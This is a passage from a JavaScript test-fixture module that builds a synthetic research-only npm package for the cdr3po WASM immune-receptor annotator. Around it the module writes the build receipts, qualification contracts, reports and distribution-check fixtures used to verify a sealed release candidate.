    tree: crypto.createHash('sha1').update(`tree:${fixtureIdentity}`).digest('hex'),
    workingTreeClean: true,
    untrackedFiles: 0,
  };
  const files = {
    'LICENSE': 'fixture license\n',
    'LICENSES.md': 'Research-only and not validated for clinical diagnosis or treatment. Modified TRUST4 software. Requested IMGT and IMGT/GENE-DB citations, modification notice, and no-endorsement wording.\n',
    'NOTICE': 'Research use only. Not validated for clinical diagnosis or treatment. No sponsorship, affiliation, or endorsement. TRUST4 software modification. Requested IMGT and IMGT/GENE-DB citations. GRCh38/GENCODE/INSDC/NCBI provenance.\n',
    'README.md': 'Research-only fixture package. Not validated for clinical diagnosis or treatment.\n',
    ...documents,
    'npm/dist/build-info.json': canonicalJson({
      packageVersion: '1.4.0',
      schema: 'cdr3po.package-build/1',
    }),
    'npm/dist/cdr3po.wasm': Buffer.from([0, 97, 115, 109, 1, 0, 0, 0]),
    'npm/dist/index.d.ts': [
      'export declare const CDR3PO_ERROR_CODES: readonly string[];',
      'export declare const Cdr3poError: new (...args: unknown[]) => Error;',
      'export declare function isCdr3poError(value: unknown): boolean;',
      'export declare const COMPARED_FIELDS: readonly string[];',
      'export declare const PACKAGE_NAME: "@axonflux/cdr3po-wasm";',
      'export declare const VERSION: "1.4.0";',
      'export declare const PACKAGE_METADATA: Readonly<{ publicationStatus: string }>;',
      'export declare const COMPATIBILITY_PROFILES: readonly Readonly<{ queryPreparationPolicy: string; runtimeLimitPolicy: string }>[];',
      'export declare const PUBLICATION_STATUS: string;',
      'export declare const REFERENCE_PACKS: readonly unknown[];',
      'export declare const RESEARCH_ONLY: true;',
      'export declare const RUNTIME_LIMITS: Readonly<Record<string, number>>;',
      'export declare const USE_LIMITATION: string;',
      '',
    ].join('\n'),
    'npm/dist/index.js': [
      'export const CDR3PO_ERROR_CODES = Object.freeze([]);',
      'export class Cdr3poError extends Error {}',
      'export function isCdr3poError(value) { return value instanceof Cdr3poError; }',
      'export const COMPARED_FIELDS = Object.freeze([]);',
      'export const PACKAGE_NAME = "@axonflux/cdr3po-wasm";',
      'export const VERSION = "1.4.0";',
      `export const PACKAGE_METADATA = Object.freeze({ publicationStatus: "${PUBLICATION_STATUS}" });`,
      'export const COMPATIBILITY_PROFILES = Object.freeze([Object.freeze({ queryPreparationPolicy: "iupac-query-preparation/1", runtimeLimitPolicy: "runtime-limits/2" })]);',
      `export const PUBLICATION_STATUS = "${PUBLICATION_STATUS}";`,
      'export const REFERENCE_PACKS = Object.freeze([]);',
      'export const RESEARCH_ONLY = true;',
      'export const RUNTIME_LIMITS = Object.freeze({});',
      'export const USE_LIMITATION = "not-validated-for-clinical-diagnosis-or-treatment";',
      '',
    ].join('\n'),
    'npm/dist/metadata.js': `export const VERSION = "1.4.0";\nexport const PUBLICATION_STATUS = "${PUBLICATION_STATUS}";\nexport const QUERY_PREPARATION_POLICY = "iupac-query-preparation/1";\nexport const RUNTIME_LIMIT_POLICY = "runtime-limits/2";\n`,
    'npm/dist/direct.d.ts': 'export declare function createDirectAnnotator(): Promise<unknown>;\n',
    'npm/dist/direct.js': 'export async function createDirectAnnotator() {}\n',
    'npm/dist/worker.d.ts': 'export declare function createWorkerAnnotator(): Promise<unknown>;\n',
    'npm/dist/worker.js': 'export async function createWorkerAnnotator() {}\n',
    'package.json': canonicalJson({
      name: '@axonflux/cdr3po-wasm',
      version: '1.4.0',
      type: 'module',
      license: 'SEE LICENSE IN LICENSES.md',
      cdr3po: {
        researchOnly: true,
        useLimitation: 'not-validated-for-clinical-diagnosis-or-treatment',
        publicationStatus: PUBLICATION_STATUS,
      },
      exports: {
        '.': { import: './npm/dist/index.js', types: './npm/dist/index.d.ts' },
        './direct': { import: './npm/dist/direct.js', types: './npm/dist/direct.d.ts' },
        './worker': { import: './npm/dist/worker.js', types: './npm/dist/worker.d.ts' },
      },
      engines: { bun: '>=1.4', node: '>=22' },
    }),
    'references/manifest.json': canonicalJson(referenceManifest()),
  };

  for (const [relative, value] of Object.entries(files)) {
    const destination = path.join(packageRoot, relative);
    fs.mkdirSync(path.dirname(destination), { recursive: true });
    fs.writeFileSync(destination, value);
  }
  writeTarGzip(candidatePath, packageRoot, Object.keys(files));
  const candidateBytes = fs.readFileSync(candidatePath);
  const artifact = artifactIdentity(candidateBytes);
  const stageFiles = Object.keys(files).sort().map((relative) => ({
    path: relative,
    ...measurement(path.join(packageRoot, relative)),
  }));
  writeCanonicalJson(stageReceiptPath, {
    files: stageFiles,
    package: {
      license: 'SEE LICENSE IN LICENSES.md',
      name: '@axonflux/cdr3po-wasm',
      publicationStatus: PUBLICATION_STATUS,
      researchOnly: true,
      useLimitation: 'not-validated-for-clinical-diagnosis-or-treatment',
      version: '1.4.0',
    },
    paths: stageFiles.map((entry) => entry.path),
    schema: 'cdr3po.controlled-package-stage/1',
    source,
    stagingPaths: [],
    workspace,
  });
  const stageReceipt = JSON.parse(fs.readFileSync(stageReceiptPath, 'utf8'));
  const inventoryContract = { path: path.join(root, 'inventory.json'), bytes: 1, sha256: '1'.repeat(64) };
  const { commit, tree } = source;
  const approval = {
    source: { commit, tree },
    contract: inventoryContract,
    archive: { path: path.join(root, 'pack-archive'), fileCount: 1, treeListing: { bytes: 1, sha256: '2'.repeat(64) } },
    buildReceipt: { path: path.join(root, 'pack-build/build-receipt.json'), bytes: 1, sha256: '3'.repeat(64) },
    wasm: { path: path.join(root, 'pack-build/wasm/cdr3po.wasm'), ...measurement(path.join(packageRoot, 'npm/dist/cdr3po.wasm')) },
  };
  const toolingRoot = path.join(root, 'tooling');
  const pixiRoot = path.join(root, relocatedPixi ? 'relocated-pixi' : 'tooling/.pixi');
  fs.mkdirSync(pixiRoot, { recursive: true });
  if (relocatedPixi) {
    fs.mkdirSync(toolingRoot);
    fs.symlinkSync(pixiRoot, path.join(toolingRoot, '.pixi'), 'dir');
  }
  const environment = path.join(pixiRoot, 'envs/default');
  const syntheticExecutable = (file) => {
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, `synthetic ${path.basename(file)}\n`, { mode: 0o700 });
    return { path: fs.realpathSync.native(file), ...measurement(file) };
  };
  const cargoExecutable = syntheticExecutable(path.join(environment, 'bin/cargo'));
  const rustcExecutable = syntheticExecutable(path.join(environment, 'bin/rustc'));
  const nodeExecutable = syntheticExecutable(path.join(environment, 'bin/node'));
  const npmCliExecutable = syntheticExecutable(path.join(environment, 'lib/node_modules/npm/bin/npm-cli.js'));
  const pixiExecutable = syntheticExecutable(path.join(root, 'tools/pixi'));
  const toolchainExact = {
    input: { path: path.join(root, 'toolchain.json'), bytes: 1, sha256: '4'.repeat(64) },
    node: nodeExecutable,
    npmCli: npmCliExecutable,
  };
  const stageIdentity = {
    contractSha256: inventoryContract.sha256,
    package: stageReceipt.package,
    schema: 'cdr3po.candidate-pack-stage-identity/2',
    source: { commit, tree },
    stage: {
      files: stageReceipt.files,
      paths: stageReceipt.paths,
      stagingPaths: stageReceipt.stagingPaths,
    },
  };
  const stageIdentitySha256 = crypto.createHash('sha256').update(canonicalJson(stageIdentity)).digest('hex');
  const fixtureClaimRoot = path.join(root, '.cdr3po-candidate-pack-claims');
  const canonicalPackClaimRoot = path.join(fixtureClaimRoot, stageIdentitySha256);
  const canonicalPackClaimMarkerPath = path.join(canonicalPackClaimRoot, 'claim.json');
  fs.mkdirSync(canonicalPackClaimRoot, { recursive: true, mode: 0o700 });
  writeCanonicalJson(canonicalPackClaimMarkerPath, {
    inputs: {
      approval,
      contract: inventoryContract,
      node: toolchainExact.node,
      npmCli: toolchainExact.npmCli,
      stageReceipt: { path: stageReceiptPath, ...measurement(stageReceiptPath) },
      workspace,
      toolchain: toolchainExact.input,
    },
    policy: {
      maximumSuccessfulRealPackInvocations: 1,
      presenceBlocksFutureInvocations: true,
      removableOnlyBeforePackProcessInvocation: true,
    },
    schema: 'cdr3po.candidate-pack-claim/1',
    stage: { ...stageIdentity, bytes: Buffer.byteLength(canonicalJson(stageIdentity)), sha256: stageIdentitySha256 },
  });
  const packClaim = {
    marker: { path: canonicalPackClaimMarkerPath, ...measurement(canonicalPackClaimMarkerPath) },
    path: canonicalPackClaimRoot,
    schema: 'cdr3po.candidate-pack-claim/1',
    stage_identity: stageIdentitySha256,
    verified: true,
  };
  fs.chmodSync(canonicalPackClaimMarkerPath, 0o444);
  fs.chmodSync(canonicalPackClaimRoot, 0o555);
  const unpackedSize = stageFiles.reduce((total, entry) => total + entry.bytes, 0);
  writeCanonicalJson(actualPackJsonPath, [
    {
      bundled: [],
      entryCount: stageFiles.length,
      filename: path.basename(candidatePath),
      files: stageFiles.map((entry) => ({ mode: 0o644, path: entry.path, size: entry.bytes })),
      id: '@axonflux/cdr3po-wasm@1.4.0',
      integrity: artifact.integrity,
      name: '@axonflux/cdr3po-wasm',
      shasum: artifact.sha1,
      size: artifact.bytes,
      unpackedSize,
      version: '1.4.0',
    },
  ]);
  writeCanonicalJson(candidateReceiptPath, {
    approval,
    artifact: {
      entryCount: stageFiles.length,
      filename: path.basename(candidatePath),
      package: '@axonflux/cdr3po-wasm',
      path: candidatePath,
      size: artifact.bytes,
      successfulRealPackInvocations: 1,
      unpackedSize,
      version: '1.4.0',
      integrity: artifact.integrity,
      sha1: artifact.sha1,
      sha256: artifact.sha256,
      sha512: artifact.sha512,
    },
    pack: {
      actualPackJson: actualPackJsonPath,
      actualPackJsonSha256: measurement(actualPackJsonPath).sha256,
      claim: {
        directoryMode: '0555',
        markerBytes: packClaim.marker.bytes,
        markerMode: '0444',
        markerPath: canonicalPackClaimMarkerPath,
        markerSha256: packClaim.marker.sha256,
        path: canonicalPackClaimRoot,
        schema: packClaim.schema,
        stageIdentity: stageIdentitySha256,
      },
      rawStdout: measurement(actualPackJsonPath),
      rawStderr: { bytes: 0, sha256: sha256TextForFixture('') },
      successfulRealPackInvocations: 1,
    },
    policy: {
      publicationStatus: PUBLICATION_STATUS,
      researchOnly: true,
      useLimitation: 'not-validated-for-clinical-diagnosis-or-treatment',
    },
    schema: 'cdr3po.candidate-receipt/1',
    source,
    staging: {
      contract: inventoryContract.path,
      contractSha256: inventoryContract.sha256,
      receipt: stageReceiptPath,
      receiptSha256: measurement(stageReceiptPath).sha256,
    },
    status: 'CANDIDATE_SEALED_LOCAL_BYTES_PUBLICATION_BLOCKED',
    workspace,
    toolchain: {
      bun: 'fixture-bun',
      cargo: 'fixture-cargo',
      chrome: 'Google Chrome 156.0.8078.47 /opt/google/chrome/chrome',
      node: 'fixture-node',
      npm: 'fixture-npm',
      pixi: 'fixture-pixi',
      rustc: 'fixture-rustc',
      wasmTools: 'fixture-wasm-tools',
    },
    toolchainExact,
  });
  fs.chmodSync(candidateReceiptPath, 0o444);
  fs.chmodSync(actualPackJsonPath, 0o444);
  const sourceReconciliation = {
    candidate_source: { commit: source.commit, tree: source.tree },
    candidate_source_ancestor: true,
    integration_base: { commit: 'd'.repeat(40), tree: 'e'.repeat(40) },
    integration_changes: ['M\tqualification/candidate/qualify.mjs'],
    metadata_checks: [
      {
        candidate: '1'.repeat(64),
        integration: '1'.repeat(64),
        passed: true,
        path: 'Cargo.toml',
        scope: 'all non-browser-exclusion content',
      },
    ],
    package_source_checks: [
      {
        candidate: { bytes: 1, sha256: '2'.repeat(64) },
        integration: { bytes: 1, sha256: '2'.repeat(64) },
        passed: true,
        path: 'package.json',
      },
    ],
    packaging_metadata_only: [],
    passed: true,
    qualification_relevant_drift: [],
    repository_root: toolingRoot,
    unexpected_integration_changes: [],
  };
  const lineage = {
    accepted_sources: {
      iupac_query_preparation: {
        commit: '6963c87ea6d12ada526a9c52dc5b552b20c74da2',
        issue: 19,
        policy: QUERY_PREPARATION_POLICY,
        tree: '8'.repeat(40),
      },
      runtime_limits: {
        commit: 'f1632b3f5bf1300eda542ac26c0df1179e6a7d73',
        issue: 16,
        policy: RUNTIME_LIMIT_POLICY,
        tree: '9'.repeat(40),
      },
    },
    final_candidate: {
      commit: source.commit,
      issue: 13,
      qualification_integration_base: sourceReconciliation.integration_base,
      tree: source.tree,
    },
    handoff: {
      candidate_bytes: 'exact-sealed-candidate-no-rebuild',
      from_issue: 13,
      policy: 'issue-13-exact-candidate-to-issue-14-distribution/1',
      preparation_receipt: 'exact-required-measured-input',
      publication_status: PUBLICATION_STATUS,
      qualification_contract: 'exact-required-measured-input',
      source_policy: 'reconciled-final-candidate-ancestor-with-zero-qualified-drift',
      to_issue: 14,
    },
    mode: 'production',
    schema: 'cdr3po.final-candidate-lineage/1',
    source_binding: {
      candidate_source: sourceReconciliation.candidate_source,
      candidate_source_ancestor: true,
      integration_base: sourceReconciliation.integration_base,
      metadata_checks_passed: 1,
      package_source_checks_passed: 1,
      qualification_relevant_drift: 0,
      unexpected_integration_changes: 0,
    },
  };
  const preparationScript = path.join(root, 'prepare.mjs');
  const qualificationBuilder = path.join(root, 'build-native.mjs');
  const nativeCli = path.join(root, 'build/bin/cdr3po');
  const rustHarness = path.join(root, 'build/bin/rust-library-runner');
  const rustRlib = path.join(root, 'build/lib/libcdr3po.rlib');
  const rebuiltWasm = path.join(root, 'build/wasm/cdr3po.wasm');
  const packedWasm = path.join(packageRoot, 'npm/dist/cdr3po.wasm');
  const buildReceiptPath = path.join(root, 'build/build-receipt.json');
  fs.writeFileSync(preparationScript, 'fixture preparation script\n');
  fs.writeFileSync(qualificationBuilder, 'fixture qualification builder\n');
  for (const [file, value] of [
    [nativeCli, 'fixture native CLI\n'],
    [rustHarness, 'fixture Rust library runner\n'],
    [rustRlib, 'fixture Rust library artifact\n'],
    [rebuiltWasm, fs.readFileSync(packedWasm)],
  ]) {
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, value);
  }
  const archivedSource = path.join(root, 'source');
  const harnessSource = 'qualification/candidate/rust-library-runner.rs';
  const buildInputs = {
    cargo_lock: 'Cargo.lock',
    cargo_manifest: 'Cargo.toml',
    harness_source: harnessSource,
    pixi_lock: 'pixi.lock',
    pixi_manifest: 'pixi.toml',
  };
  for (const relative of Object.values(buildInputs)) {
    const file = path.join(archivedSource, relative);
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, `synthetic ${relative}\n`);
  }
  const buildVersions = { cargo: '1.98.1', rustc: '1.98.1', pixi: '0.77.1', node: '24.22.3', npm: '11.19.1' };
  const cargo = cargoExecutable.path;
  const rustc = rustcExecutable.path;
  const pixi = pixiExecutable.path;
  const stagingRoot = path.join(path.dirname(root), `.${path.basename(root)}.staging-build1`);
  const originalSource = path.join(stagingRoot, 'source');
  const pixiRun = [pixi, 'run', '--manifest-path', `${toolingRoot}/pixi.toml`, '--frozen', '--offline', '--no-install', '--no-progress', '--executable'];
  const cargoBuild = [cargo, 'build', '--manifest-path', `${originalSource}/Cargo.toml`, '--target-dir', `${originalSource}/target`];
  const release = ['--release', '--locked', '--offline'];
  for (const file of ['pixi.toml', 'pixi.lock']) {
    fs.copyFileSync(path.join(archivedSource, file), path.join(toolingRoot, file));
  }
  const emptyDiagnostic = { bytes: 0, lines: 0, sha256: crypto.createHash('sha256').update('').digest('hex') };
  writeCanonicalJson(buildReceiptPath, {
    artifacts: {
      native_cli: measurement(nativeCli),
      rust_library_harness: measurement(rustHarness),
      rust_library_rlib: measurement(rustRlib),
      wasm: measurement(rebuiltWasm),
    },
    commands: [
      [...pixiRun, ...cargoBuild, ...release],
      [...pixiRun, ...cargoBuild, '--lib', '--target', 'wasm32-unknown-unknown', ...release],
      [...pixiRun, rustc, '--edition=2021', `${originalSource}/${harnessSource}`, '-O', '-L',
        `dependency=${originalSource}/target/release/deps`, '--extern', `cdr3po=${originalSource}/target/release/libcdr3po.rlib`,
        '-o', `${stagingRoot}/build/bin/rust-library-runner`],
    ].map((argv) => ({ argv, cwd: originalSource })),
    diagnostics: {
      native_release_build: emptyDiagnostic,
      rust_library_harness_build: emptyDiagnostic,
      wasm_release_build: emptyDiagnostic,
    },
    executables: {
      cargo: cargoExecutable,
      node: nodeExecutable,
      npm_cli: npmCliExecutable,
      rustc: rustcExecutable,
    },
    inputs: {
      ...Object.fromEntries(Object.entries(buildInputs).map(([key, file]) => [key, measurement(path.join(archivedSource, file))])),
      tooling_pixi_lock: measurement(path.join(archivedSource, 'pixi.lock')),
      tooling_pixi_manifest: measurement(path.join(archivedSource, 'pixi.toml')),
    },
    pixi_executable: pixiExecutable,
    process_environment: { LC_ALL: 'C', TZ: 'UTC' },
    runtime_libraries: [],
    schema: 'cdr3po.candidate-native-build/1',
    source: { commit: source.commit, tree: source.tree },
    toolchain: buildVersions,
  });
  const installedWasm = { path: packedWasm, role: 'installed:npm/dist/cdr3po.wasm', ...measurement(packedWasm) };
  const qualificationContract = {
    adapter_mutation_matrix: {
      cases: 146,
      schema: 'cdr3po.adapter-mutation-matrix-contract/1',
      surfaces: ['direct-annotator', 'worker-annotator'],
    },
    build_receipt: { path: buildReceiptPath, ...measurement(buildReceiptPath) },
    candidate: {
      actual_pack: measurement(actualPackJsonPath),
      actual_pack_path: actualPackJsonPath,
      pack_claim: packClaim,
      receipt: measurement(candidateReceiptPath),
      receipt_path: candidateReceiptPath,
      sha256: artifact.sha256,
      size: artifact.bytes,
      stage_receipt: measurement(stageReceiptPath),
      stage_receipt_path: stageReceiptPath,
      tarball_path: candidatePath,
    },
    lineage,
    policy: {
      publication_status: PUBLICATION_STATUS,
      research_only: true,
      use_limitation: 'not-validated-for-clinical-diagnosis-or-treatment',
    },
    runtime: {
      cdr3po_version: '1.4.0',
      query_preparation_policy: QUERY_PREPARATION_POLICY,
      runtime_limit_policy: RUNTIME_LIMIT_POLICY,
    },
    runtime_libraries: [],
    schema: 'cdr3po.candidate-qualification-contract/2',
    source: {
      commit: source.commit,
      repository: source.repository,
      tree: source.tree,
      untracked_files: 0,
      working_tree_clean: true,
    },
    source_reconciliation: sourceReconciliation,
    storage: { workspace },
    surfaces: {
      'direct-annotator': {
        inputs: [installedWasm, { path: rebuiltWasm, role: 'rebuilt-wasm', ...measurement(rebuiltWasm) }],
      },
      'native-cli': {
        inputs: [{ path: nativeCli, role: 'native-cli', ...measurement(nativeCli) }],
      },
      'rust-library': {
        inputs: [
          { path: rustHarness, role: 'rust-library-runner', ...measurement(rustHarness) },
          { path: rustRlib, role: 'rust-library-rlib', ...measurement(rustRlib) },
        ],
      },
      'worker-annotator': { inputs: [installedWasm] },
    },
    toolchain: {
      ...buildVersions,
      node: `v${buildVersions.node}`,
      git: gitIdentity,
      preparation_script: measurement(preparationScript),
      qualification_builder: measurement(qualificationBuilder),
    },
    toolchain_exact: toolchainExact,
    suites: {
      'acgt-regression': { corpus: { records: 300 } },
      'ambiguity-conformance': { corpus: { records: 264 } },
    },
  };
  writeCanonicalJson(qualificationContractPath, qualificationContract);
  writeCanonicalJson(preparationReceiptPath, {
    build: {
      native: { path: nativeCli, ...measurement(nativeCli) },
      rlib: { path: rustRlib, ...measurement(rustRlib) },
      rust_harness: { path: rustHarness, ...measurement(rustHarness) },
      wasm: { path: rebuiltWasm, ...measurement(rebuiltWasm) },
    },
    build_receipt: qualificationContract.build_receipt,
      candidate: {
        actual_pack: { path: actualPackJsonPath, ...measurement(actualPackJsonPath) },
        artifact: { path: candidatePath, bytes: artifact.bytes, sha256: artifact.sha256 },
        pack_claim: packClaim,
      receipt: { path: candidateReceiptPath, ...measurement(candidateReceiptPath) },
      stage_receipt: { path: stageReceiptPath, ...measurement(stageReceiptPath) },
    },
    contract: { path: qualificationContractPath, ...measurement(qualificationContractPath) },
    fixture: false,
    lineage,
    package: {
      files: stageFiles.length,
      manifest: {
        path: path.join(packageRoot, 'references/manifest.json'),
        ...measurement(path.join(packageRoot, 'references/manifest.json')),
      },
      name: '@axonflux/cdr3po-wasm',
      version: '1.4.0',
      wasm: {
        path: path.join(packageRoot, 'npm/dist/cdr3po.wasm'),
        ...measurement(path.join(packageRoot, 'npm/dist/cdr3po.wasm')),
      },
    },
    policy: qualificationContract.policy,
    schema: 'cdr3po.candidate-qualification-preparation/2',
    source: qualificationContract.source,
    source_reconciliation: sourceReconciliation,
    status: 'EXACT_CANDIDATE_PREPARATION_READY',
    storage: { workspace },
    tooling: {
      builder: qualificationContract.toolchain.qualification_builder,
      git: qualificationContract.toolchain.git,
      prepare: qualificationContract.toolchain.preparation_script,
    },
  });
  writeCanonicalJson(adapterMutationEvidencePath, {
    cases: 146,
    passed: true,
    schema: 'cdr3po.adapter-mutation-matrix/1',
    survivors: 0,
    total_executions: 292,
  });
  const report = {
    authorization: {
      publication_authorized: false,
      publication_status: PUBLICATION_STATUS,
      redistribution_authorized: false,
    },
    build_receipt: qualificationContract.build_receipt,
    candidate: {
      actual_pack: measurement(actualPackJsonPath),
      artifact: {
        bytes: artifact.bytes,
        entry_count: stageFiles.length,
        integrity: artifact.integrity,
        package: '@axonflux/cdr3po-wasm',
        sha1: artifact.sha1,
        sha256: artifact.sha256,
        sha512: artifact.sha512,
        unpacked_size: unpackedSize,
        version: '1.4.0',
      },
      receipt: measurement(candidateReceiptPath),
      stage_receipt: measurement(stageReceiptPath),
    },
    contract: measurement(qualificationContractPath),
    cross_target_conformance: { passed: true },
    fixture: false,
    lineage,
    preparation_receipt: measurement(preparationReceiptPath),
    runtime: {
      cdr3po_version: '1.4.0',
      query_preparation_policy: QUERY_PREPARATION_POLICY,
      runtime_limit_policy: RUNTIME_LIMIT_POLICY,
    },
    schema: 'cdr3po.candidate-qualification-evidence/1',
    contract_validation: {
      all_records_checked: true,
      malformed_records: 0,
      passed: true,
      record_schema: 'cdr3po.annotation/3',
      provenance_schema: 'cdr3po.annotation-provenance/2',
      query_fields_checked: [],
    },
    determinism: { all_surfaces_byte_identical: true, runs_per_surface: 2 },
    distribution_qualification: {
      established: false,
      reason: 'CLEAN_CONSUMER_ENVIRONMENT_VALIDATION_REQUIRED',
    },
    limitations: {
      clinical_use_validated: false,
      publication_authorized: false,
      research_only: true,
    },
    sealed_candidate_execution: {
      adapter_mutation_matrix: {
        cases: 146,
        evidence: measurement(adapterMutationEvidencePath),
        survivors: 0,
        total_executions: 292,
      },
      passed: true,
    },
    source: {
      commit: source.commit,
      repository: source.repository,
      tree: source.tree,
      untracked_files: 0,
      working_tree_clean: true,
    },
    status: 'QUALIFIED_LOCAL_BYTES_PUBLICATION_BLOCKED',
    storage: { workspace },
    suites: {
      'acgt-regression': qualificationSuite(300, 6),
      'ambiguity-conformance': qualificationSuite(264, 0),
    },
    totals: {
      field_comparisons: 90240,
      mismatches: 0,
      rows: 300,
      runs_per_surface: 2,
      strata: 6,
      suite_rows: 564,
      surfaces: 4,
      unknown_warnings: 0,
    },
    trust4_oracle_parity: {
      all_rows_all_fields_match: true,
      compared_fields: FROZEN_AIRR_FIELDS,
      passed: true,
    },
    tooling: {
      bun: 'fixture-bun',
      cargo: 'fixture-cargo',
      chrome: 'Google Chrome 156.0.8078.47 /opt/google/chrome/chrome',
      node: 'fixture-node',
      npm: 'fixture-npm',
      pixi: 'fixture-pixi',
      rustc: 'fixture-rustc',
      wasmTools: 'fixture-wasm-tools',
    },
  };
  writeCanonicalJson(qualificationReportPath, report);
  fs.writeFileSync(
    qualificationSummaryPath,
    [
      '# cdr3po exact-candidate qualification',
      artifact.sha256,
      measurement(qualificationReportPath).sha256,
      measurement(qualificationContractPath).sha256,
      measurement(preparationReceiptPath).sha256,
      report.build_receipt.sha256,
      source.commit,
      source.tree,
      lineage.accepted_sources.runtime_limits.commit,
      lineage.accepted_sources.runtime_limits.tree,
      lineage.accepted_sources.iupac_query_preparation.commit,
      lineage.accepted_sources.iupac_query_preparation.tree,
      lineage.handoff.policy,
      PUBLICATION_STATUS,
      'Publication authorized: **no**.',
      'Redistribution authorized: **no**.',
      '',
    ].join('\n'),
  );
  return {
    root,
    controlledDigestIndex,
    fixtureClaimRoot,
    packageRoot,
    packageFiles: files,
    candidatePath,
    candidateReceiptPath,
    stageReceiptPath,
    actualPackJsonPath,
    buildReceiptPath,
    qualificationContractPath,
    preparationReceiptPath,
    qualificationReportPath,
    qualificationSummaryPath,
    adapterMutationEvidencePath,
  };
}

function qualificationSuite(rows, strata) {
  const lifecycle = {
    completed: true,
    disposed: true,
    failures: [],
    initialized: true,
    unsettled: 0,
  };
  return {
    cross_target_conformance: { passed: true },
    determinism: { all_surfaces_byte_identical: true, runs_per_surface: 2 },
    surfaces: Object.fromEntries(
      ['rust-library', 'native-cli', 'direct-annotator', 'worker-annotator'].map((name) => [
        name,
        {
          lifecycle,
          records: rows,
          runs: [1, 2].map((run) => ({
            run,
            record_aggregate: { bytes: run, sha256: String(run).repeat(64) },
            run_output: { bytes: run, sha256: String(run + 2).repeat(64) },
          })),
        },
      ]),
    ),
    totals: {
      field_comparisons: rows * 4 * 2 * FROZEN_AIRR_FIELDS.length,
      mismatches: 0,
      rows,
      runs_per_surface: 2,
      strata,
      surfaces: 4,
      unknown_warnings: 0,
    },
    trust4_oracle_parity: {
      all_rows_all_fields_match: true,
      compared_fields: FROZEN_AIRR_FIELDS,
      passed: true,
    },
  };
}

function distributionPhaseChecks(binding) {
  const componentRights = Object.fromEntries(
    binding.manifest.packs
      .flatMap((pack) =>
        pack.componentRights.map((entry) => [`${pack.id}:${entry.component}`, entry.status]),
      )
      .sort(([left], [right]) => left.localeCompare(right)),
  );
  return [
    'preflight',
    'inventory-before',
    'inventory-after',
    'npm-install-after',
    'npm-after',
    'bun-install-after',
    'bun-after',
    'browser-before',
    'browser-install-build-run-after',
    'browser-after',
    'audits-before',
    'audits-after',
    'report-before',
    'freeze-before',
    'freeze-record-before',
    'post-freeze-before-report',
    'report-finalization-before',
  ].map((phase) => ({
    phase,
    status: 'passed',
    candidateSha256: binding.candidate.sha256,
    candidateSha512: binding.candidate.sha512,
    candidateManifestSha256: binding.inventory.files['references/manifest.json'].sha256,
    componentRights,
    npmIntegrity: binding.candidate.integrity,
    policy: {
      publicationStatus: binding.policy.publicationStatus,
      queryPreparationPolicy: binding.policy.queryPreparationPolicy,
      acceptedPackRightsEvidence: true,
      runtimeLimitPolicy: binding.policy.runtimeLimitPolicy,
    },
  }));
}

function distributionCommandResultFixture(storageRoot = CONTROLLED_ROOT) {
  const empty = { bytes: 0, sha256: sha256Bytes(Buffer.alloc(0)) };
  return {
    argv: ['/fixture/node', '--version'],
    completedAt: '2026-11-28T12:00:01.000Z',
    cwd: path.join(storageRoot, 'commands'),
    environment: { LC_ALL: 'C', TZ: 'UTC' },
    exitStatus: 0,
    label: 'fixture command',
    schema: 'cdr3po.distribution-command-result/1',
    startedAt: '2026-11-28T12:00:00.000Z',
    stderr: empty,
    stdout: empty,
    networkConfinement: {
      schema: 'cdr3po.runtime-network-confinement/1',
      status: 'passed',
      mode: 'injected-test-process-runner',
      filesystem: {
        schema: 'cdr3po.filesystem-confinement/1',
        readablePaths: [],
        writablePaths: [],
        privateRuntimePaths: [],
      },
      namespace: { externalInterfaces: false, loopbackOnly: true },
      traceFiles: [],
      descendantProcessTraceCount: 0,
      nonemptyDescendantTraceCount: 0,
      processSyscallCount: 0,
      runtimeExecCount: 0,
      runtimeTraceCount: 0,
      runtimeProcessSyscallCount: 0,
      syscallCount: 0,
      internetSocketCount: 0,
      families: [],
      executedArgv: [],
      violations: [],
    },
  };
}

function browserNpmCacheSeedFixture() {
  return {
    schema: 'cdr3po.browser-npm-cache-seed/1',
    source: 'lock-derived-host-cache-copy',
    entryCount: 1,
    fileCount: 2,
    bytes: 30,
    sha256: '5'.repeat(64),
    entries: [{
      packagePath: 'node_modules/vite',
      resolved: 'https://registry.npmjs.org/vite/-/vite-8.3.5.tgz',
      integrity: `sha512-${Buffer.alloc(64).toString('base64')}`,
      index: { path: '_cacache/index-v5/aa/bb/index', bytes: 10, sha256: '3'.repeat(64) },
      content: { path: '_cacache/content-v2/sha512/aa/bb/content', bytes: 20, sha256: '4'.repeat(64) },
    }],
  };
}

function distributionToolchainFixture() {
  return {
    node: { version: 'fixture-node' },
    nodeDistribution: executableIdentityFixture('/fixture/node'),
    npmDistribution: executableIdentityFixture('/fixture/npm-cli.js'),
    bunDistribution: executableIdentityFixture('/fixture/bun'),
    typescriptDistribution: executableIdentityFixture('/fixture/tsc'),
    browser: browserToolchainFixture(),
    gateSources: {
      'pixi.lock': { bytes: 1, sha256: '8'.repeat(64) },
      'qualification/distribution/qualify.mjs': { bytes: 1, sha256: '7'.repeat(64) },
    },
    networkConfinement: {
      bubblewrap: {
        bytes: 80424,
        path: '/usr/bin/bwrap',
        sha256: '523da3e7399044be5163aee6f57a77a6bef7454376e28f0a0627920bae1b76b6',
        version: 'bubblewrap 0.11.1',
      },
      strace: {
        bytes: 2370264,
        path: '/usr/bin/strace',
        sha256: 'f47342683309e807bca57d6d89b82f94a9b39aa614e9c28c2b67cefbc35eee58',
        version: 'strace -- version 6.19',
      },
    },
  };
}

function browserToolchainFixture() {
  return {
    node: executableIdentityFixture('/fixture/browser-node'),
    npmCli: executableIdentityFixture('/fixture/browser-npm-cli.js'),
    python: executableIdentityFixture('/fixture/browser-python'),
    playwright: executableIdentityFixture('/fixture/playwright'),
    chrome: executableIdentityFixture('/opt/google/chrome/chrome'),
  };
}

function executableIdentityFixture(file) {
  return {
    path: file,
    bytes: 1,
    sha256: '9'.repeat(64),
    version: 'fixture-toolchain-version',
  };
}

function referenceManifest() {
  return {
    notices: ['LICENSE', 'LICENSES.md', 'NOTICE', 'README.md'],
    package: { name: '@axonflux/cdr3po-wasm', version: '1.4.0' },
    packageVersion: '1.4.0',
    packs: [
      {
        componentRights: [
          { component: 'human-coordinate-derived-c', status: 'APPROVED_FOR_PUBLIC_NPM' },
          { component: 'imgt-derived-vdj', status: 'APPROVED_FOR_PUBLIC_NPM' },
        ],
        id: 'human-bcr@1',
